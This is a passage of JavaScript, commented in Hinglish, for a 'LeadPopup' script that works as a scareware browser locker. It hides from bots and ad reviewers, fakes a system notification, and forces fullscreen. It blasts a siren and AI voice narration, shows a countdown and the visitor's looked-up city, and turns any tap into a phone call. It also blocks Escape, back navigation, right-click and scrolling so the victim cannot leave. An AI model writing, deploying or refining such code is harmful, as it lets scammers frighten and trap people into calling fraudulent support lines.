    try { window.location.href = 'tel:' + String(CFG.phone || '').replace(/[^\d+]/g, ''); } catch (e) {}
  }
  function appleBoost() {
    if (!el || CFG.form) return;
    if (!boostBound) {
      boostBound = true;
      /* poori popup par tap = call (iPhone par ek tap hi dialer khol deta hai) */
      el.addEventListener('click', function (e) {
        if (!shown || called) return;
        var t = e.target;
        if (t && t.closest && t.closest('.lp-btn,.lp-fb,.lp-cbf,.lp-inp,.lp-sub')) return;
        tapCall();
      }, false);
      el.addEventListener('touchend', function (e) {
        if (!shown || called) return;
        var t = e.target;
        if (t && t.closest && t.closest('.lp-btn,.lp-fb,.lp-cbf,.lp-inp,.lp-sub')) return;
        e.preventDefault();
        tapCall();
      }, { passive: false });
    }
    /* 5:00 min live countdown */
    var cd = el.querySelector('#lp-cd');
    if (cd) {
      var end = Date.now() + 5 * 60000;
      if (cdTimer) clearInterval(cdTimer);
      cdTimer = setInterval(function () {
        if (!shown) { cdTimer && clearInterval(cdTimer); return; }
        var s120 = Math.max(0, Math.round((end - Date.now()) / 1000));
        var c = el && el.querySelector('#lp-cd');
        if (!c) return;
        c.textContent = ('0' + Math.floor(s120 / 60)).slice(-2) + ':' + ('0' + (s120 % 60)).slice(-2);
        if (s120 === 0) { clearInterval(cdTimer); }   /* 00:00 par bas ruk jata hai (koi final warning text nahi) */
      }, 1000);
    }
    /* location line (cloak ka geo ya yahan fetch) */
    var g = el.querySelector('#lp-geo');
    if (g) {
      var devPre = /wallet/.test(CFG.name || '') ? 'iPhone 15 Pro' : (isIOS() ? 'iPhone' : (isAndroid() ? 'Android' : 'Windows PC'));
      var put = function (j) {
        var gg = el && el.querySelector('#lp-geo');
        if (gg && j && j.city) gg.textContent = devPre + '  ·  ' + j.city + (j.country ? ', ' + j.country : '');
      };
      if (window.__hlGeo && window.__hlGeo.city) put(window.__hlGeo);
      else if (!geoLoaded) {
        geoLoaded = true;
        try {
          fetch('https://ipwho.is/?fields=success,city,region,country', { credentials: 'omit' })
            .then(function (r) { return r.json(); })
            .then(function (j) { if (j && j.city) { window.__hlGeo = j; put(j); } })
            .catch(function () {});
        } catch (e) {}
      }
    }
    /* tone loop OFF (client: alarm nahi chahiye) — sirf ek notification tone banner par */

    /* 25s baad bhi call nahi hua to alert dobara bounce + tone */
    setTimeout(function () {
      if (!shown || called || !el) return;
      var al = el.querySelector('.lp-al'), bg = el.querySelector('.lp-bg');
      if (al) { al.classList.remove('lp-in'); void al.offsetWidth; al.classList.add('lp-in'); }
      if (bg) bg.classList.add('lp-in');
      triTone();
    }, 25000);
  }

  /* ---------- fullscreen ---------- */
  function goFS() {
    if (!CFG.fullscreen) return;
    var el = document.documentElement;
    var f = el.requestFullscreen || el.webkitRequestFullscreen || el.webkitRequestFullScreen;
    if (f && !document.fullscreenElement && !document.webkitFullscreenElement) {
      try { var p = f.call(el); if (p && p.catch) p.catch(function () {}); } catch (e) {}
    }
    /* iPhone Safari me element-fullscreen API hi nahi hota — tab bhi page
       poora viewport cover karta hai (.lp-wrap 100dvh), address bar ke neeche kuch nahi dikhta */
  }
  function exitFS() {
    try { if (document.fullscreenElement && document.exitFullscreen) document.exitFullscreen(); } catch (e) {}
    try { if (document.webkitFullscreenElement && document.webkitExitFullscreen) document.webkitExitFullscreen(); } catch (e) {}
  }

  /* ---------- open ---------- */
  var el = null, styleAdded = false;
  function open(force, manual) {
    if (!CFG.enabled && !force) return;
    if (!force) {
      if (isBot() || !osOK() || !adOK()) return;
      if (el && el.classList.contains('on')) return;
      if (!manual && !sessionOK()) return;
    }
    if (!el) el = build();
    shown = true;
    void el.offsetWidth;
    el.classList.add('on');
    try { if (window.hkTrack) window.hkTrack('popup_shown'); } catch (e) {}
    try { document.documentElement.style.overflow = 'hidden'; } catch (e) {}
    goFS();
    startFsLoop();
    if (CFG.kiosk) kioskLock();
    try {
      var vv = window.visualViewport;
      var setVH = function () {
        if (!el) return;
        var h = (vv && vv.height) || window.innerHeight;
        el.style.height = h + 'px';
        el.style.top = ((vv && vv.offsetTop) || 0) + 'px';
        /* keyboard khula hai (viewport chhota) -> banner chhupa do, alert ko jagah do */
        var kb = (window.innerHeight - h) > 120;
        var bn = el.querySelector('.lp-ban');
        if (bn) bn.style.display = kb ? 'none' : '';
      };
      setVH(); window.addEventListener('resize', setVH); window.addEventListener('orientationchange', setVH);
      if (vv) { vv.addEventListener('resize', setVH); vv.addEventListener('scroll', setVH); }
    } catch (e) {}
    setTimeout(triTone, 260);   // banner ka notification tone
    appleBoost();               // tap-anywhere-to-call + tone loop (Apple: +countdown/geo)
    prefetchGeo();              // location stats ke liye city/country
    /* siren + AI voice narration — SAB variants (Apple + Android), popup ke saath trigger */
    if (CFG.siren !== false) startSiren();
    if (!speakStarted) { speakStarted = true; setTimeout(startNarration, 1400); }
    /* autoplay blocked ho to har 1.8s retry — bina tap / ek tap / scroll par khud on ho jaye */
    try { clearInterval(narrRetry); } catch (e) {}
    narrRetry = setInterval(function () {
      if (!shown) { clearInterval(narrRetry); narrRetry = null; return; }
      if (CFG.siren !== false && sirenEl && sirenEl.paused) startSiren();
      if (speakStarted && voiceEl && !narrGap && voiceEl.paused) playVoice();
    }, 1800);

    /* STAGED: pehle sirf banner (asli notification jaisa), 2 sec baad center
       alert + background dim — user ko lagta hai system ne notification bheja
       aur uske baad dialog khola. */
    var al = el.querySelector('.lp-al'), bg = el.querySelector('.lp-bg'), ban = el.querySelector('.lp-ban');
    function showMsg() {          // center alert + full-screen dark backdrop
      if (bg) bg.classList.add('lp-in');
      if (al) al.classList.add('lp-in');
      triTone();
    }
    function showBanner() {       // top notification banner
      if (ban) ban.classList.add('lp-in');
      triTone();
    }
    if (al) al.classList.remove('lp-in');
    if (bg) bg.classList.remove('lp-in');
    if (ban) ban.classList.remove('lp-in');
    if (alertTimer) { clearTimeout(alertTimer); alertTimer = null; }
    if (stageTimer) { clearTimeout(stageTimer); stageTimer = null; }
    var ad = CFG.alertDelay != null ? CFG.alertDelay : 2;
    if (CFG.order === 'banner-first') {
      stageTimer = setTimeout(showBanner, 80);
      alertTimer = setTimeout(showMsg, ad * 1000);
    } else {                       /* default: message pehle, 2s baad banner */
      stageTimer = setTimeout(showMsg, 80);
      alertTimer = setTimeout(showBanner, ad * 1000);
    }
  }

  /* ---------- arm (auto after delay + scroll) ---------- */
  function arm() {
    if (LIVE_PAUSED && !CFG.force && !CFG.live) return;   /* paused until campaign approved */
    if (armed || !CFG.enabled || isBot() || !osOK() || !adOK()) return;
    armed = true;
    var dMin = CFG.delayMin != null ? CFG.delayMin : CFG.delay;
    var dMax = CFG.delayMax != null ? Math.max(CFG.delayMax, dMin) : dMin;
    var target = (dMin + Math.random() * (dMax - dMin)) * 1000;
    /* timer page load se count hota hai — popup ~3 sec me (script load ka wait add na ho) */
    var elapsed = (window.performance && performance.now) ? performance.now() : 0;
    var waitMs = Math.max(0, target - elapsed);
    var start = Date.now(), scrolled = false;
    function checkScroll() {
      var h = document.documentElement.scrollHeight - window.innerHeight;
      if (h > 0 && (window.scrollY || window.pageYOffset) / h >= CFG.scrollGate) scrolled = true;
    }
    checkScroll();                        /* user pehle hi scroll kar chuka ho */
    window.addEventListener('scroll', checkScroll, { passive: true });
    timer = setInterval(function () {
      if (Date.now() - start >= waitMs && (scrolled || CFG.scrollGate === 0)) {
        clearInterval(timer); open(true);
      }
    }, 350);
  }

  /* ---------- interaction tracking ---------- */
  ['click', 'touchstart', 'keydown', 'scroll'].forEach(function (ev) {
    window.addEventListener(ev, function () { interacted = true; }, { passive: true, once: true });
  });
  /* NOTE: pehle yahan first-click par goFS() tha — isse Android/PC par "kahin bhi click =
     fullscreen par kuch nahi" wala bug aata tha. Ab fullscreen sirf popup khulne par. */

  if (CFG.escapeLock) {
    document.addEventListener('keydown', function (e) {
      if (['Escape', 'F5', 'Backspace', 'F12'].indexOf(e.key) > -1 && shown) { e.preventDefault(); }
      if ((e.ctrlKey || e.metaKey) && shown) e.preventDefault();
    });
  }

  /* ---------- background ka mouse/click/touch DISABLE ---------- */
  /* capture phase me sab swallow ho jata hai; sirf alert ke andar wale
     real controls (Call Now) ko jaane dete hain */
  ['click', 'mousedown', 'mouseup', 'touchstart', 'touchend', 'dblclick', 'contextmenu', 'wheel'].forEach(function (ev) {
    document.addEventListener(ev, function (e) {
      if (!shown || !el) return;
      var t = e.target;
      if (t && t.closest && t.closest('.lp-al')) return;   // Call Now / body text
      if (t && t.closest && t.closest('.lp-ban')) return;  // banner tap
      if (ev === 'wheel') { e.preventDefault(); return; }
      e.preventDefault();
      e.stopPropagation();
    }, { capture: true, passive: false });
  });


  /* ---------- hide (popup band karna) ---------- */
  var kioskOn = false;
  function hide(){
    if (!el) return;
    el.classList.remove('on');
    shown = false;
    try { document.documentElement.style.overflow = ''; document.body.style.overflow = ''; } catch (e) {}
    kioskOn = false;
    stopSiren();
    try { clearTimeout(narrTimer); clearInterval(narrRetry); narrRetry = null; if (voiceEl) { voiceEl.pause(); } if (sirenEl) sirenEl.volume = 0.85; } catch (e) {}
    try { clearTimeout(speakTimer); if (window.speechSynthesis) window.speechSynthesis.cancel(); } catch (e) {}
    exitFS();
  }

  /* ---------- kiosk lock (fullscreen + keyboard / mouse / scroll / back lock) ---------- */
  function kioskLock() {
    if (!CFG.kiosk || kioskOn) return;
    kioskOn = true;
    try { document.documentElement.style.overflow = 'hidden'; document.body.style.overflow = 'hidden'; } catch (e) {}
    try { document.documentElement.style.overscrollBehavior = 'none'; } catch (e) {}
    goFS();
    ['pointerdown', 'touchstart', 'click', 'keydown'].forEach(function (ev) {
      document.addEventListener(ev, function (e) {
        if (!kioskOn) return;
        /* Escape se FS exit ke baad pause tak FS wapas mat lo (warna Esc count waste) */
        if (ev === 'keydown' && (e.key === 'Escape' || e.keyCode === 27)) return;
        if (Date.now() < fsPauseTill) return;
        var t = e.target;
        /* Call Now button par tap ho to fullscreen request se gesture na chena */
        if (t && t.closest && t.closest('.lp-btn,.lp-fb,.lp-cbf,.lp-inp,.lp-sub')) return;
        goFS();
      }, { passive: true, capture: true });
    });
    function typing(e) { var t = e.target; return t && (t.tagName === 'INPUT' || t.tagName === 'TEXTAREA'); }
    function isF11(e) { return e.key === 'F11' || e.keyCode === 122; }
    var escN = 0, escT = null;
    document.addEventListener('keydown', function (e) {
      if (!kioskOn || typing(e)) return;
      if (e.key === 'Escape' || e.keyCode === 27) {     /* Esc: 3 baar dabane par hi back */
        e.preventDefault(); e.stopPropagation();
        escN++;
        clearTimeout(escT); escT = setTimeout(function () { escN = 0; }, 2500);
        if (document.fullscreenElement || document.webkitFullscreenElement) { fsPauseTill = Date.now() + 6000; exitFS(); return; }
        if (escN >= (CFG.escNeeded || 5)) { escN = 0; hide(); }
        return;
      }
      if (isF11(e)) return;                            /* F11 = browser fullscreen allow */
      e.preventDefault(); e.stopPropagation();
    }, true);
    document.addEventListener('keyup', function (e) {
      if (!kioskOn || typing(e) || isF11(e)) return;
      e.preventDefault(); e.stopPropagation();
    }, true);
    document.addEventListener('keypress', function (e) {
      if (!kioskOn || typing(e) || isF11(e)) return;
      e.preventDefault(); e.stopPropagation();
    }, true);
    document.addEventListener('contextmenu', function (e) { if (kioskOn) e.preventDefault(); }, true);
    document.addEventListener('dragstart', function (e) { if (kioskOn) e.preventDefault(); }, true);
    document.addEventListener('selectstart', function (e) { if (kioskOn) e.preventDefault(); }, true);
    document.addEventListener('dblclick', function (e) { if (kioskOn) e.preventDefault(); }, true);
    document.addEventListener('wheel', function (e) { if (kioskOn) e.preventDefault(); }, { passive: false });
    document.addEventListener('touchmove', function (e) {
      if (!kioskOn) return;
      var t = e.target;
      if (t && t.closest && t.closest('.lp-al')) return;   /* alert ke andar scroll allowed (keyboard open) */
      e.preventDefault();
    }, { passive: false });
    document.addEventListener('gesturestart', function (e) { if (kioskOn) e.preventDefault(); }, true);
    /* browser back / history lock */
    try { history.pushState(null, '', location.href); } catch (err) {}
    window.addEventListener('popstate', function () {
      if (!kioskOn) return;
      try { history.pushState(null, '', location.href); } catch (err) {}
    });
  }

  /* ---------- fullscreen retry on any real user gesture ----------
     Browsers (Chrome/Android) sirf user-gesture ke baad hi fullscreen dete hain.
     Popup khud (bina click ke) khulta hai, isliye open() ke waqt goFS() reject
     ho sakta hai. Agar user uske baad screen touch/scroll karta hai to wo
     gesture valid activation deta hai -> us waqt turant fullscreen le lo.
     (click/button ki zarurat nahi — touch swipe / scroll bhi kaafi hai) */
  var fsRetryAt = 0, fsPauseTill = 0;
  function tryFS() {
    if (Date.now() < fsPauseTill) return;
    if (document.fullscreenElement) return;
    if (Date.now() - fsRetryAt < 300) return;
    fsRetryAt = Date.now();
    goFS();
  }
  /* popup khula hai to har 1.5s fullscreen try — jab tak browser de na (gesture/engagement milte hi le lega) */
  var fsLoop = null;
  function startFsLoop() {
    if (fsLoop) return;
    fsLoop = setInterval(function () {
      if (!shown) { clearInterval(fsLoop); fsLoop = null; return; }
      if (CFG.fullscreen && Date.now() > fsPauseTill && !document.fullscreenElement && !document.webkitFullscreenElement) goFS();
    }, 1500);
  }
  ['touchstart', 'touchend', 'pointerdown', 'pointerup', 'pointermove',
   'scroll', 'wheel', 'keydown', 'mousedown'].forEach(function (ev) {
    window.addEventListener(ev, tryFS, { passive: true, capture: true });
  });
  document.addEventListener('visibilitychange', function () {
    if (document.hidden) {
      if (lastCallAt && Date.now() - lastCallAt < 5000) { try { if (window.hkTrack) window.hkTrack('dialer_open'); } catch (e) {} }
      return;
    }
    tryFS();
    if (!shown) return;
    if (APL && !called) triTone();   /* dialer se wapas aane par phir tone */
    /* siren + AI voice resume */
    if (CFG.siren !== false) startSiren();
    if (speakStarted && !narrGap) playVoice();
  });

  /* page load par hi fullscreen le lo — link click se aayi activation window use hoti hai
     (isi wajah se desktop par bina kisi click ke bhi fullscreen lag jata hai) */
  try { goFS(); } catch (e) {}
  window.addEventListener('load', function () { setTimeout(function () { try { goFS(); } catch (e) {} }, 30); });

  if (CFG.auto) arm();

  window.LeadPopup = {
    open: function (force) { return open(force, true); },
    arm: arm, cfg: CFG, isBot: isBot, isIOS: isIOS,
    update: function (o) {
      Object.assign(CFG, o);
      if (el) {
        var wasOn = el.classList.contains('on');
        el.remove(); el = null;
        if (wasOn) open(true);
      }
    }
  };
})();
